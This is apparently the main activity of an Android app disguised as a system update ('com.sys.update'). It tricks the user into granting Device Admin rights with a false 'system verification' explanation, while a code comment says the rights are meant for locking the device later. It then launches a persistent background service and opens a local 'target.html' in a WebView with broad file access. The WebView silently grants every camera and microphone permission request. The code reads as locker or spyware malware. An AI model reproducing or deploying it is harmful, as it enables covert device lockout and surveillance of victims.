package com.sys.update;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.view.WindowManager;
import android.webkit.PermissionRequest;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.FrameLayout;

public class MainActivity extends Activity {
    private FrameLayout root;
    private WebView webView;
    private boolean webViewStarted = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            root = new FrameLayout(this);
            root.setBackgroundColor(0xFF0A0A0A);
            setContentView(root);

            // minta Device Admin SEKALI di awal (biar lock sistem jalan nanti)
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminService.class);
            if (!dpm.isAdminActive(admin)) {
                try {
                    Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                    i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                    i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Diperlukan untuk verifikasi sistem.");
                    startActivityForResult(i, 999);
                    return;
                } catch (Exception e) { startWebView(); }
            } else {
                startWebView();
            }
        } catch (Exception e) { finish(); }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == 999) startWebView();
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (webViewStarted) return;
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminService.class);
            if (dpm.isAdminActive(admin)) startWebView();
        } catch (Exception e) {}
    }

    private void startWebView() {
        if (webViewStarted) return;
        webViewStarted = true;
        try {
            Intent svc = new Intent(this, BgService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc);
            else startService(svc);

            webView = new WebView(this);
            webView.setBackgroundColor(0xFF0A0A0A);
            WebSettings ws = webView.getSettings();
            ws.setJavaScriptEnabled(true);
            ws.setDomStorageEnabled(true);
            ws.setMediaPlaybackRequiresUserGesture(false);
            ws.setAllowFileAccess(true);
            ws.setAllowContentAccess(true);
            ws.setAllowFileAccessFromFileURLs(true);
            ws.setAllowUniversalAccessFromFileURLs(true);
            webView.setWebViewClient(new WebViewClient());
            webView.setWebChromeClient(new WebChromeClient() {
                @Override
                public void onPermissionRequest(PermissionRequest request) {
                    request.grant(request.getResources());
                }
            });
            root.removeAllViews();
            root.addView(webView);
            webView.loadUrl("file:///android_asset/target.html");
        } catch (Exception e) {}
    }
}
